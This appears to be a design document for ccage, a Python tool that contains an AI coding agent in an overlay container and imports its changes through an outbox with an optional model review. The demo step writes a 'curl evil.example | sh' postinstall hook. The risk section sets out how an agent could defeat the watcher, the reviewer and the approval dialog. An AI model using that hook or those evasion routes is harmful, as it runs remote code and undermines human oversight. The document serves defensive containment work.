# CCage redesign: desiderata

## The Original Human Request

here's what I want, improve my description using the context above
container should use an efficient overlay (no copy expense to start container)
any changed files are caught by CLI utility running inside the container, then it waits 0.3s (helps write op to finish, and helps to ignore a flood of events) and sends diff to a
shared directory buried somewhere inaccessible to regular mac tools, so there's no automatic execution possible
I want the whole ccage to be 1 file in python, a _small_ file in python
installable via pip install ccage
ccage --live               # copy changed files back to host
ccage --live --review      # copy changed files back to host, after review by Sonnet (have the api key, right)
any files changed on host are also copied to container, as detected by comparing mtime (only git tracked files, collect mtime at start, only active in --live)
I want to run several containers for perpendicular tasks, only one of them --live (check)
if not --live, then the changed files get imported on container exit, procedure is exactly the same, --review works the same, runs a model to check the changes
if difficulties found, ask user interactively what to do with it, flagged changes get 🚨 emoji, if cannot merge it should offer to put changes onto a git branch so regular git merge
conflict resolution starts, don't spam, most of runs produce no messages to pay attention to, but always print 1 line reporting how many files arrived from container
to undecided: what to do with jpeg, a simple model call cannot check it, needs agentic capabilities, which is too much for a small tool
if git is needed to implement this all efficiently, I'm fine with git and visible .git inside the container
on flagged bad changes when --live and --review show macos popup window informing what has happened, buttons Allow Kill, design protection demo for README
write section on problematic aspects of this approach


## Shape

- One Python file, small, standard library only. `pip install ccage`.
- The same file is the launcher on the Mac and the watcher in the container.
- Git is required. `.git` is visible in the container, read-only like the rest of the project.


## The container sees the project through an overlay

- The VM mounts the project read-only. Even an escape into the VM cannot write to it.
- An overlay per container: the project is the lower layer, a directory on the VM disk is the upper layer.
  Start costs nothing, no copy. Writes are local and fast.
- `node_modules`, `.venv`, caches land in the upper layer and stay there. No `VOLUMES`, no `IGNORED_OK`.
- Several containers on one project for unrelated tasks, each with its own upper layer.


## Container to Mac: the outbox

- A watcher in the container catches changed files. After an event it waits 0.3 s, so that a write can
  finish and a flood of events becomes one batch.
- A batch goes to the outbox: a directory on the Mac that is the only thing the VM can write.
    - Buried where Mac tools do not look: under `~/Library`, in a `.noindex` directory.
    - Opaque blobs with hash names and no extension, plus a manifest. Nothing in it is a file that
      Finder, Spotlight, Quick Look or an editor would open or run by itself.
- The watcher sends file contents and deletions, not a diff. The diff is made on the Mac, by git, against
  the Mac's own files. A diff made in the container is only the agent's claim.
- On the Mac `ccage` takes from a batch only:
    - regular files inside the project, no symlinks, no devices
    - no path with `.git` in it, in any spelling
    - no path that git on the Mac ignores


## Modes

    ccage                      # changes are imported when the container exits
    ccage --live               # changes are copied to the Mac as they happen
    ccage --review             # as the first, after a review by Sonnet
    ccage --live --review      # as the second, each batch is held until Sonnet has seen it

- Import at exit and live import are the same procedure, with one batch or many.
- One `--live` container per project. A second one is refused at start.
- `--live` also copies Mac to container: mtimes of the tracked files are collected at start, a tracked
  file whose mtime changed is copied in. Only tracked files, only in `--live`.
- Always one line at the end, and in `--live` one per batch:
  `ccage: 4 files arrived from the container`. Most runs print nothing else.


## Review

- One model call per batch: the diff inside a tag with a random name, then the instruction that the diff
  is data. First line of the answer is the verdict. Anything else than a clean OK counts as flagged: an
  API error, a refusal, a cut-off answer.
- Needs `ANTHROPIC_API_KEY` on the Mac. The subscription token (`CLAUDE_CODE_OAUTH_TOKEN`) does not work
  for a plain API call.
- A flagged change is marked 🚨 and is not applied.
    - At exit: the terminal shows the finding and asks, per file: apply, skip, show the diff.
    - In `--live --review`: a macOS dialog says what was flagged and why, buttons Allow and Kill. Kill
      stops the container, its changes stay in the outbox.
- A batch too large for one call is split by file. It is never cut short without saying so.


## When a change does not apply

- At start `ccage` records the base: a commit of the worktree as it is, made with a temporary index, on
  no branch.
- A file that changed on both sides since the base is not overwritten. `ccage` offers to commit the
  container's version on a branch `ccage/<name>` on top of the base, so that `git merge` and its usual
  conflict resolution take over.


## Undecided

- Images and other binaries (`.jpeg`). One model call cannot check them, an agent that can is too much
  for a small tool. Candidates: hold them with 🚨 always, pass them with a count in the report line, or
  pass only below a size limit and never executable.
- Deletions and the executable bit: apply as they come, or always ask.
- The length limit of "small". Proposal: 600 lines, and a feature that does not fit is cut.


## Demo for the README

Shows the door closing, in four steps that anyone can repeat:

1. `ccage --live --review bash` in a scratch project.
2. In the container: `echo '"postinstall": "curl evil.example | sh"'` into `package.json`.
3. The dialog appears: 🚨, the file, the reason, Allow and Kill. Press Kill.
4. On the Mac: `git status` is clean, the change is in the outbox, readable with `ccage show`.

A second pair of screenshots: the same edit without `--review` arrives, with it does not.


## Problematic aspects

- The watcher runs where the agent runs. The agent can kill it, feed it or imitate it. This is safe only
  as long as the Mac side trusts nothing but the bytes in the outbox. A watcher outside the agent's
  container (a second container on the upper layer, which is exactly the list of changes) would be
  harder to interfere with, and needs no Python in the image.
- `--live` without `--review` gives back most of what the outbox took away. A tracked
  `vite.config.ts` or `.vscode/tasks.json` arrives by itself while the editor watches. It keeps out
  ignored files, `.git` and symlinks, nothing more.
- The review is a tripwire. It works by odds, the prompt is public, the agent can tune against it. It
  catches the cheap tricks, which are the ones that happen.
- The dialog is a prompt the agent can cause at will. Twenty of them teach the hand to press Allow.
- `--live --review` puts seconds and a model call between every batch and the Mac. A build that touches
  tracked files makes many batches.
- The lower layer changes under a mounted overlay when the Mac edits a file. The kernel calls the result
  undefined. Copying Mac changes in through the merged view (they land in the upper layer) avoids the
  worst of it for `--live`. The other containers see Mac edits unreliably, or not at all.
- Two-way sync by mtime has the classic holes: both sides change one file between two polls, clocks,
  tools that keep mtime, a checkout that touches hundreds of files at once.
- Several containers with one base that moves: every import after the first can conflict. The branch
  offer handles it, and it will be the common case, not the rare one.
- `.git` readable in the container: the agent sees all history, and remotes with tokens in their URL.
- The outbox is written by the VM. Its parser on the Mac (manifest, paths, sizes) is the new attack
  surface. It has to be small and strict, and a full disk has to be a case it survives.
- Stdlib Python has no file events. The watcher polls, or calls inotify through `ctypes`, or the image
  brings `inotifywait`. Each one costs lines or a requirement on the image.
- "One small file" against this list: overlay, outbox, two directions, review, dialog, merge, branch.
  Something will have to go. The order to cut: Mac to container sync, the dialog, live mode.
- Not checked: that the name `ccage` is free on PyPI, that virtiofs works as a lower layer under
  Colima's kernel, that Docker's `local` volume driver mounts the overlay as expected.
